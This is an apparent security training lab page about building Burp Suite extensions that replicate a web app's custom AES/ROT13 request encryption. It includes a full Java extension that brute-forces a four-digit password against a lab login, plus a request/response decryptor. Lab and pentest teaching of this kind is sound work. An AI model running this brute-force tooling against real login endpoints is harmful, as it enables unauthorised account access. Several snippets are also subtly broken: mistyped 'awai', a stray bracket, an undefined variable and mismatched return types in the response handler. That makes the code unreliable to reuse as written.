---
title: "Custom Tooling Using Burp"
date: 2026-12-05
weight: 7
---


## 1. Introduction
- In this session, we will focus on using **Burp plugins** to create tools and exploit them. Burp acts as an intercepting proxy, allowing you to view and modify requests and responses as the web application interfaces with it. 
- Burp has several features, such as repeating requests or performing automated brute forcing of specific requests and payloads. This makes plugins a unique option when you need additional versatility in your tooling to be used in an automated and manual fashion. 


## 2. Using a Proxy for Custom Tooling
### 2.1 Custom Crypto Cryptonite
- Custom plugins play a large role mobile applications testing due to custom cryptography. Mobile applications are a tad bit special as they are  full applications that execute in an untrusted environment. Nothing stops a threat actor from downloading a mobile application from the playstore and pulling it apart to find potential weaknesses and vulnerabilities. 
- Furthormore, mobile applications can be instrumented using tools such as [Frida](), allowing threat actors and pentasters to atler the behavious of the application and attempt to directly interface with the API server backing the application. 
- The issue stems from the fact that a threat actor has full control of the mobile phone, which means it is an untrusted environment.

- In an attempt to protect mobile applications and their backing APIs, developers will often take two approaches:
    - Mobile binary protections such as Source code obfuscatin, root detection, and hook detection will be introduced.
    - Custom cryptography will be implmented in the requests and responses made to backing API.

- Latter creates an interesting problem both for pentesting and red teaming. If we cant alter the parameters or payloads in the requests being made, we cant really attack the API. Therefore, we need to reverse engineer the custom cryptography to allow ourselves to reproduce the steps in order to alter the parameters.
- Sometimes, even the response has custom cryptography, meaning we cant even read the output from the server without taking some steps. 
- Usually, the custom cryptography steps will remain static for all the requests, meaning that once we have reverse engineered it once, we can apply the same steps for the subsequent requests.

- This places us in the unque position, the custom tooling we need isnt really for an exact exploitation goal, such as creating a brute force or vulnerability scanner, Rather, we need custom tooling to perform repetitive cryptography steps, allowing us to gain access to the rawa requests and responses and then use our main tooling for testing or red teaming. As such, the ideal position for this tooling is within an intercepting proxy, which will perform these steps for each requests that is made.


### 2.2 Intercepting Proxies

| Decision Factor | Burp Suite | Fiddler | Owasp ZAP | Caido |
|-----------------|----------------|-------|------------|--------|
| platform suport | windows, macOS, linux | windows, | windows, macOS, linux | windows, macOS, linux |
| plugin suport | extensions in java, python, ruby | .Net scripting | Add-ons in java, js | js/ts scripitng|
| ease of plugin development | High (burp extender API and community examples) | Medium (required .Net knowledge) | Medium (ZAP scripting interface and good docs) | high (modern, dev friendly APIs) |
| Community & Ecosystem | larget-extensive library and strong support | medium less security focused community | large-active open source security community | growing - A newer tool but with the strong momentum |
| Licence | Commericial (free tier with limitations) | free | free and open-source | free (oper-core with paid supoort model )|
| performance with larget volumes of requests | high - optimized for intensive workflows | medium - can lag under load | medium - memory intensive at times | high - designed for modern performance needs |


### 2.3 Beautiful Burp
- Mobile applications often introduce custom cryptographic layers to protect requests and responses. Our gaol is not to break the cryptography itself but to understand and replicate the steps so we can decrypt, inspect, and modify API communication.
- To do this efficiently, we need tooling that can hook into every requests and response, apply repeatable logic, and provide a smooth developer experiance for custom plugins, Burp excels in this space. Some of the main reasons for its popularity are:
    - Burp offeres a robust extender API, which Allows for the development of plugins in Java, Ruby, Python (via Jython).
    - Plugins can hook into every part of requests/response lifecycle, giving precise control.
    - A large and active community means there are plenty of reference plugins and support forums from which to learn. If you are tyring to reverse engineer a custom crypto function, chances are someone has done something similar with the burp.
    - Burp lets you intercept traffic at any point and modify it manually or automatically. when paired with custom plugins, this makes it possible to decrypt the parameters, re-encrypt the modified ones before sending, and present cleartext responses to you, the tester.

- For this task, we will be using burp suite as our intercepting proxy of choice, while several tools offere powerfull interception, and scripting capabilities, burp suit stands out due to its maturity, and widespread use in mobile application security testing.





## 3. Using extension in Burp
- Burp offers built-in extensions that enhance basic security testing capabilities, such as logging, request/response modification, and simple automoation. Some of the extensions are available for free, while few require Burp Professional.

### 3.1 Playing with the Extensions
- Open Burp, Click on `BApp Store` to view multiple extensions offered by burp and uploaded by communities users worldwide.
- In this task, we will install famours extension, `Decoder Improved`, which allows for the encoding and decoding of URLs and HTML, and hasing input. This extension comes in handy when you are dealing with a complex web applcations that has incorporated multiple encoding mechanims. Therefore instead of using any other application or custom script, you can simp.ey use this extension to perform decoding.

- This is a simple example of how extensions help a pentester ease routine tasks. Burp offers a variety of other extensions, such as Hackvertor, Logger++, XSS Validator, Turbo Intruder and many more, to enable automation and custom tooling.



## 4. Creating a Basic Burp Extension
- Now that we understand how burp extension work, we will create a simple burp extension to enable automation while pentesting a website. 
- During the reconnaissance phase, we found that `ecorp_user` is the username for the website, and the password contains 4 digits, which means the correct password lies in the range of 0000 to 9999. However, during source code analysis, we noticed that username/password are not being sent directly to the script at `http://SECOND_VM_IP:8443/static/form-submit.js`, we see that the code generates an AES key, encrypts the username, password, and then encodes the data before sending the request.

- The following JS snipper shows how the web application encrypts credentials before sending them.
```js

async function getSecretKey(key) {
    return await window.crypto.subtle.importKey("raw", key, "AES-CBC", true,
        ["encrypt", "decrypt"]
    );
}

async function encryptMessage(key, message) {
	console.log(key);
	console.log(message);
    iv = enc.encode("0000000000000000").buffer;
    return await window.crypto.subtle.encrypt(
      {
        name: "AES-CBC",
        iv
      },
      key,
      message
    );
}

async function decryptMessage(key, message) {
    iv = enc.encode("0000000000000000").buffer;
    return await window.crypto.subtle.decrypt(
      {
        name: "AES-CBC",
        iv
      },
      key,
      message
    );
}

const rawAesKey = window.crypto.getRandomValues(new Uint8Array(16));
const aesKey = awai getSecretKey(rawAesKey);
let rawdata = "username=" + formDataObj["username"] + "&password=" + formDataObj["password"];
let data = window.btoa(String.fromCharCode(new Uint8Array(awai encryptMessage(aesKey, enc.encode(rawdata).buffer))));
```


### 4.1 Challenge
- As a pentester, we need to automate the brute force proces. Since Burp's built-in intercepter and intruder cant handle customised encryption as per our scenario, we must develop a custom brup extension to automate the attack.
- This is where burp extensions become invaluable, allowing us to replicate the encryption process through custom code and perform brute force attacks as per the scenerio.

### 4.2 Basics of Brup Extensions
- A burp extension is essentially a `JAR` file that we load into burp suite to extend its funcationality. these extensions are written in java and interact with Burp Suite's API to automate pentesting.
- At its core, a Burp extension is simple java program that extends the `Montoya API` and implements essential functions, such as `intialize()`, allowing it to integrate with Burp suite. to create a basic brup extension, we need to:
    - write a java class implementing Burp extension
    - use `MontoyaAPI` to interact with the Burp
    - Compile the program into a jar file and load it into the burp suit.

### 4.3 Developing the extension
- Project structure
```bash
101Burp/
│── src/
│   ├── main/
│   │   ├── java/
│   │   │   ├── BruteForce.java  #Main Source Code
│── build.gradle  #Contains dependencies, in this case Montoya API.
│── settings.gradle # specifies project name, other gradle settigs  
│── gradlew  
│── gradlew.bat  
```

- BruteForce.java Important code.
```java

public class BruteForce implements BurpExtension {
    private MontoyaApi api;
    private static final String FIXED_IV = "0000000000000000";

    @Override
    public void initialize(MontoyaApi api) {
        // The initialize method is the entry point for the Burp extension. 
        // When Burp loads the extension, this method is invoked. 
        // It sets the extension name. 
        // this method ensures that the UI for the extension is created by calling `SwingUtilities.invokeLater(this::createUI)`. 
        this.api = api;
        api.extension().setName("Burp Password Brute-Forcer");
        SwingUtilities.invokeLater(this::createUI);
    }

    private void createUI() {
        // It is responsible for building the GUI for extension.
        // It creates a simple JFrame windows with two labelled text fields for username and server URL, along with a Start Attack Button.
        // When buttong is pressed, it starts a new thread that calles `startBruteForce()`.

        // creating jframe window
        JFrame frame = new JFrame("Brute Force Attack");
        frame.setSize(300, 180);
        frame.setDefaultCloseOperation(JFrame.DISPOSE_ON_CLOSE);
        frame.setLayout(new GridBagLayout());
        frame.setResizable(false);
        GridBagConstraints gbc = new GridBagConstraints();
        gbc.insets = new Insets(5, 5, 5, 5);
        gbc.fill = GridBagConstraints.HORIZONTAL;
        gbc.gridx = 0;
        gbc.gridy = 0;
        
        // adding field useranem
        frame.add(new JLabel("Username:"), gbc);
        JTextField usernameField = new JTextField("ecorp_user");
        gbc.gridx = 1;
        frame.add(usernameField, gbc);
        gbc.gridx = 0;
        gbc.gridy = 1;
        
        // adding field server url
        frame.add(new JLabel("Server URL:"), gbc);
        JTextField urlField = new JTextField("SECOND_VM_IP:8443");
        gbc.gridx = 1;
        frame.add(urlField, gbc);

        // adding button
        JButton startButton = new JButton("Start Attack");
        gbc.gridx = 0;
        gbc.gridy = 2;
        gbc.gridwidth = 2;
        gbc.fill = GridBagConstraints.CENTER;
        frame.add(startButton, gbc);
        
        frame.setLocationRelativeTo(null);
        frame.setVisible(true);

        startButton.addActionListener((ActionEvent e) -> {
            frame.dispose();
            new Thread(() -> startBruteForce(usernameField.getText().trim(), urlField.getText().trim())).start();
        });
    }


    private String decryptAES(byte[] key, byte[] encryptedData) throws Exception {
        Cipher cipher = Cipher.getInstance("AES/CBC/PKCS5Padding");
        IvParameterSpec iv = new IvParameterSpec(FIXED_IV.getBytes(StandardCharsets.UTF_8));
        SecretKey secretKey = new javax.crypto.spec.SecretKeySpec(key, "AES");
        cipher.init(Cipher.DECRYPT_MODE, secretKey, iv);
        return new String(cipher.doFinal(encryptedData), StandardCharsets.UTF_8);
    }

    private SecretKey generateAESKey() throws Exception {
        KeyGenerator keyGen = KeyGenerator.getInstance("AES");
        keyGen.init(128);
        return keyGen.generateKey();
    }

    private String base64EncodeWithPadding(byte[] data) {
        String encoded = Base64.getEncoder().encodeToString(data);
        while (encoded.length() % 4 != 0) {
            encoded += "=";
        }
        return encoded;
    }

    private byte[] encryptAES(String data, SecretKey key) throws Exception {
        Cipher cipher = Cipher.getInstance("AES/CBC/PKCS5Padding");
        IvParameterSpec iv = new IvParameterSpec(FIXED_IV.getBytes(StandardCharsets.UTF_8));
        cipher.init(Cipher.ENCRYPT_MODE, key, iv);
        return cipher.doFinal(data.getBytes(StandardCharsets.UTF_8));
    }


    private void startBruteForce(String username, String serverUrl) {
        // performs the brute force attack by iterating through password values from 0001 to 9999.
        // It constructs the encrypted payload requests, sends it to the server, and logs the response.
        // if the password is found, a success message is displayed.


        // validating username and server url
        if (username.isEmpty() || serverUrl.isEmpty()) {
            api.logging().logToOutput("Invalid input: Username or URL is empty.");
            return;
        }
        api.logging().logToOutput("Starting password brute-force on " + serverUrl + " with username: " + username);

        // unpacking serverurl to host,port
        String[] parts = serverUrl.split(":");
        if (parts.length != 2) {
            api.logging().logToOutput("Error: Invalid server URL format. Use format: 10.10.188.207:8443");
            return;
        }

        String host = parts[0];
        int port;
        try {
            port = Integer.parseInt(parts[1]);
        } catch (NumberFormatException e) {
            api.logging().logToOutput("Error: Invalid port number.");
            return;
        }

        // creating session, similar to requests.Session() in python
        HttpService httpService = HttpService.httpService(host, port, true);

        // bruteforcing passwords from 1 to 9999
        for (int i = 1; i <= 9999; i++) {
            String password = String.format("%04d", i);

            try {
                // generating base64 encoded AES key 
                SecretKey aesKey = generateAESKey();
                String encodedKey = base64EncodeWithPadding(aesKey.getEncoded());

                // encrypting the rawdata with AES and forming the post body.
                String rawdata = "username=" + username + "&password=" + password;
                byte[] encryptedData = encryptAES(rawdata, aesKey);
                String encodedData = base64EncodeWithPadding(encryptedData);
                String postBody = "mac=" + URLEncoder.encode(encodedKey, "UTF-8") +
                        "&data=" + URLEncoder.encode(encodedData, "UTF-8");

                // CreateHttpRequest builds a raw HTTP string, and 
                // HttpRequest bundles that raw message with the httpService destination.
                // fire the raw packet over the network 
                // HttpRequest request = HttpRequest.httpRequest(httpService, createHttpRequest(postBody, host));

                HttpRequest request = HttpRequest.httpRequest()
                    .withService(httpService)
                    .withMethod("POST")
                    .withPath("/login")
                    .withAddedHeader("Host", host)
                    .withAddedHeader("Content-Type", "application/x-www-form-urlencoded")
                    .withBody(postBody);
                    
                HttpResponse response = api.http().sendRequest(request).response();

                int statusCode = response.statusCode();
                String responseBody = response.bodyToString();

                api.logging().logToOutput("Password: " + password +
                        " | Status: " + statusCode +
                        " | Response: " + responseBody);

                if (statusCode == 200 && responseBody.contains("result=")) {
                    try {
                        String encryptedBase64 = responseBody.split("=")[1].trim();
                        String base64Decoded = java.net.URLDecoder.decode(encryptedBase64, StandardCharsets.UTF_8);
                        byte[] decodedEncryptedData = Base64.getDecoder().decode(base64Decoded);
                        byte[] decodedKey = Base64.getDecoder().decode(encodedKey);
                        String decryptedResult = decryptAES(decodedKey, decodedEncryptedData);

                        api.logging().logToOutput("Decryption Success: " + decryptedResult);

                        // displaying output message in the output pane.
                        SwingUtilities.invokeLater(() ->
                                JOptionPane.showMessageDialog(null,
                                        "Success! Password is: " + password +
                                                "\nDecrypted Response: " + decryptedResult,
                                        "Brute Force Success",
                                        JOptionPane.INFORMATION_MESSAGE)
                        );

                    } catch (Exception e) {
                        api.logging().logToError("Decryption Failed: " + e.getMessage());
                    }
                    break;
                }

                if (statusCode == 500) {
                    api.logging().logToOutput(" Server returned 500, waiting before retrying...");
                    Thread.sleep(1000);
                }

            } catch (Exception e) {
                api.logging().logToError("Error on password " + password + ": " + e.getMessage());
            }
        }

        api.logging().logToOutput("Brute-force complete!");
    }


    private String createHttpRequest(String body, String serverUrl) {
        // its constructs a POST request with the necessary heder and body.
        return "POST /login HTTP/1.1\r\n" +
                "Host: " + serverUrl + "\r\n" +
                "Content-Type: application/x-www-form-urlencoded\r\n" +
                "Content-Length: " + body.length() + "\r\n" +
                "\r\n" +
                body;

    }

}

```

### 4.4 Building the Burp Extension
- Now that we understand the basic structure and functionality of our burp extension, its time to build and compile it into a jar file, which we cna later load into burp suite.
```bash
# get into the project root dir.
# resolve the dependencies and compile the java source code, and package into JAR file.
gradle build

# once buid is finished, compiled JAR will be auto stored in the build/libs/ dir.
# Next step, is to lad it into the Burp Suite. 
#   To do this open burp, and navigate to Extensions tAb.
#   click on `Add` buttong to begin the importing the JAR file.
#   proceed with Next, 
#   Once, completed, it displayes with the extension window we created with username, server url, start attack button.

```

## 5. Modifying a Burp Extension
- If the application uses a slightly different way to encrypt the request and response than the authentication layer, as shown in the endpoint, `/static/form-verify-submit.js`.
### 5.1 How the web application encryts the data

- Before we modify the burp extension, let's understand hwo the javascript code encrypts authentication requests. The key components are:
- **ROT13 Encoding:** Before encrypting, the username, and secret are obfuscated using `ROT13`

    ```js
    function rot13(message) {
        const originalAlpha = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
        const cipher = "nopqrstuvwxyzabcdefghijklmNOPQRSTUVWXYZABCDEFGHIJKLM";
        return message.replace(/[a-z]/gi, letter => cipher[originalAlpha.indexOf(letter)]);
    }
    ```
    - ROT13 shifts each letter 13 places forward, wrapping around to the begining if necessary. 
    - Exampe: `ecorp_user` --> `rpebc_hfre`, 
    - `0007` --> no effect, since ROT13 only affects the letters.

- **AES key generation:** A random AES key is generated for each request.
    ```js
    
    const rawAESKey = window.crypto.getRandomValues(new Uint8Array(16));
    const aesKey = await getSecretKey(rawAesKey);
    <!-- getSecretKey imports the random key into AES-CBC mode -->
    ```
- **Encrypting credentials:**
    ```js
    let rawdata = "username=" + rot13(formDataObj["username"]) + "&secret=" + rot13(formDataObj["secret"]);
    let data = window.btoa(String.fromCharCode(...new Uint8Array(await encryptMessage(aesKey, enc.encode(rawdata).buffer))));
    ```
    - ROT13-encoded creds are: "username=rpebc_hfre&secret=0007"
    - this string is AES-encrypted using the random key and fixed IV: "0000000000000000"
    - encrypted bytes are base64-encoded before being sent

- **Submitting the request:** 
    ```js
    body: "mac=" + encodeURIComponent(window.btoa(String.fromCharCode(...rawAesKey))) +
       "&data=" + encodeURIComponent(data)
    ```
    - `mac=` contains the base64-encoded AES key
    - `data=` contais the base64 encoded encrypted credentials


### 5.2 How Burp Extention Decrypts the data
- this how we modified the Above extension for handling the requests and responses from server.

```java
public class BurpExtender implements BurpExtension, HttpHandler {
    private MontoyaApi api;
    private static final String FIXED_IV = "0000000000000000"; // 16-byte IV
    private Logging logging;

    @Override
    public void initialize(MontoyaApi api) {
        // Burp extension begins execution through its initialize() method, 
        // which registers itself within Burp Suite and sets up an HTTP handler.
        this.api = api;
        this.logging = api.logging();
        api.extension().setName("Burp Decryptor");

        // Register the HTTP request handler
        api.http().registerHttpHandler(this);
        logging.logToOutput("Extension Loaded Successfully");
    }

    private byte[] decryptAES(byte[] encryptedData, byte[] key) throws Exception {
        // decryptAES() function to reverse the encryption. 
        // The function takes the encrypted data and the extracted AES key, 
        // then decrypts it using AES-CBC with PKCS5 padding, 
        // applying the same IV ("0000000000000000") that was used by the JavaScript.
        
        Cipher cipher = Cipher.getInstance("AES/CBC/PKCS5Padding");
        IvParameterSpec iv = new IvParameterSpec(FIXED_IV.getBytes(StandardCharsets.UTF_8));
        SecretKeySpec secretKey = new SecretKeySpec(key, "AES");

        cipher.init(Cipher.DECRYPT_MODE, secretKey, iv);
        return cipher.doFinal(encryptedData);
    }

    private String rot13(String text) {
        // The rot13() function shifts each letter back by 13 places in the alphabet, 
        // converting "rpebc_hfre" back into "ecorp_user", and 
        // "frperg" back into "secret".
        StringBuilder result = new StringBuilder();
        for (char c : text.toCharArray()) {
            if (Character.isLetter(c)) {
                if (Character.isUpperCase(c)) {
                    result.append((char) ('A' + (c - 'A' + 13) % 26));
                } else {
                    result.append((char) ('a' + (c - 'a' + 13) % 26));
                }
            } else {
                result.append(c);
            }
        }
        return result.toString();
    }
    
    private String doubleDecodeParameterNames(String decodedText) {
        StringBuilder finalDecoded = new StringBuilder();
        String[] params = decodedText.split("&");

        for (String param : params) {
            String[] keyValue = param.split("=", 2);
            if (keyValue.length == 2) {
                String doubleDecodedKey = rot13(keyValue[0]);
                finalDecoded.append(doubleDecodedKey).append("=").append(keyValue[1]).append("&");
            } else {
                finalDecoded.append(param).append("&");
            }
        }

        return finalDecoded.length() > 0 ? finalDecoded.substring(0, finalDecoded.length() - 1) : finalDecoded.toString();
    }

    @Override
    public RequestToBeSentAction handleHttpRequestToBeSent(HttpRequestToBeSent requestToBeSent) {
        // Each intercepted request is passed to `handleHttpRequestTobeSent()
        // where it is analysed for the presence of mac, data params = AES key, encryted creds

        
        String requestBody = requestToBeSent.body().toString();

        // Extract MAC (AES key) and data (encrypted payload)
        Pattern macPattern = Pattern.compile("mac=([^&]+)");
        Pattern dataPattern = Pattern.compile("data=([^&]+)");

        Matcher macMatcher = macPattern.matcher(requestBody);
        Matcher dataMatcher = dataPattern.matcher(requestBody);

        // base64 decoding the aesKey, and encrytpedData incase they exist.
        if (macMatcher.find() && dataMatcher.find()) {
            try {
                byte[] aesKey = Base64.getDecoder().decode(URLDecoder.decode(macMatcher.group(1), StandardCharsets.UTF_8));
                byte[] encryptedData = Base64.getDecoder().decode(URLDecoder.decode(dataMatcher.group(1), StandardCharsets.UTF_8));

                // Decrypt AES-CBC encrypted data
                byte[] decryptedBytes = decryptAES(encryptedData, aesKey);
                String decryptedData = new String(decryptedBytes, StandardCharsets.UTF_8).trim();

                // Since the original JavaScript obfuscated the credentials using ROT13 before encryption, 
                // we must apply ROT13 again to restore the original values.
                String firstPassRot13 = rot13(decryptedData);
                String finalDecryptedData = doubleDecodeParameterNames(firstPassRot13);

                // Log fully decoded request
                logging.logToOutput("\n===== [Decrypted Request] =====");
                logging.logToOutput(finalDecryptedData);
                logging.logToOutput("========================================\n");
            } catch (Exception e) {]
                logging.logToError("Request decryption failed: " + e.getMessage());
            }
            
        } else {
            logging.logToOutput("\n===== [Involid request, cant capture mac, data] =====");

        }
        
        return RequestToBeSentAction.continueWith(requestToBeSent);
    }

    @Override
    public ResponseReceivedAction handleHttpResponseReceived(HttpResponseReceived responseReceived) {
        // we must also process and decrypt the responses from the server
        // The server response follows a similar encryption pattern as the request.
        // Instead of transmitting the authentication result in plaintext, 
        // the server encrypts it using AES-CBC with same IV and sends it in the `result= parameter`.
        // to handle this, the extension uses `handleHttpResponseReceived(), which is triggered wheenver an HTTP response passes through Burp Suite.

        // collecting the encrypted server respnse.
        String responseBody = responseReceived.body().toString();
        
        // extract the result= value, a base64-encoded encrypted value.
        Pattern resultPattern = Pattern.compile("result=([^&]+)");
        Matcher resultMatcher = resultPattern.matcher(responseBody);

        // if it found, proceed with the decoding.
        if (resultMatcher.find()) {
            try {
                // Retrieve the AES key from the original request
                String requestBody = responseReceived.initiatingRequest().body().toString();
                Pattern macPattern = Pattern.compile("mac=([^&]+)");
                Matcher macMatcher = macPattern.matcher(requestBody);

                if (!macMatcher.find()) {
                    logging.logToError("Could not retrieve AES key from request.");
                    return ResponseReceivedAction.continueWith(responseReceived);
                }
                // decoded value of aesKey
                byte[] aesKey = Base64.getDecoder().decode(URLDecoder.decode(macMatcher.group(1), StandardCharsets.UTF_8));

                // decrypt the result= value now with the retrived AES Key
                byte[] decryptedResponseBytes = decryptAES(encryptedResponse, aesKey);
                String decryptedResponse = new String(decryptedResponseBytes, StandardCharsets.UTF_8).trim();

                // Appling ROT13 decoding to retrieve the original message:
                String finalDecryptedResponse = rot13(decryptedResponse);

                //  the decrypted authentication response is logged 
                logging.logToOutput("\n===== [Decrypted Response] =====");
                logging.logToOutput(finalDecryptedResponse);
                logging.logToOutput("========================================\n");

            } catch (Exception e) {
                logging.logToError("Response decryption failed: " + e.getMessage());
            }
        }
        return ResponseToBeRecievedAction.continueWith(responseToBeReceived);
}

```






























